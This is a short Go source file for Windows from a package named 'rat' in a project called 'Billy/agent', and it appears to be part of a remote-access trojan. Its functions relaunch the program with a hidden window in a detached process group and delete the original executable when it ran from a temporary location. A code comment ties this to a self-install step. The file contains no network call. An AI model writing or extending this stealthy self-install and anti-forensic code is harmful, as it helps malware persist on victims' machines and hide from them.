//go:build windows

package rat

import (
	"Billy/agent/internal/pathutil"
	"os"
	"os/exec"

	"golang.org/x/sys/windows"
)

func acquireSingleInstance() (*os.File, bool) {
	return nil, true
}

func relaunch(path string) error {
	cmd := exec.Command(path)
	cmd.SysProcAttr = &windows.SysProcAttr{
		HideWindow:    true,
		CreationFlags: windows.CREATE_NEW_PROCESS_GROUP,
	}
	return cmd.Start()
}

func cleanupOriginal(originalPath string) error {
	if !pathutil.IsEphemeral(originalPath) {
		return nil
	}

	// os.Exit(0) in rat.Run fires right after selfInstalling returns, so a
	// plain goroutine would die mid-sleep and never delete the original.
	// Block here instead: the relaunched copy works independently, so a few
	// seconds of waiting in this (ephemeral-path) process is acceptable.
	pathutil.RemoveWithRetry(originalPath)

	return nil
}
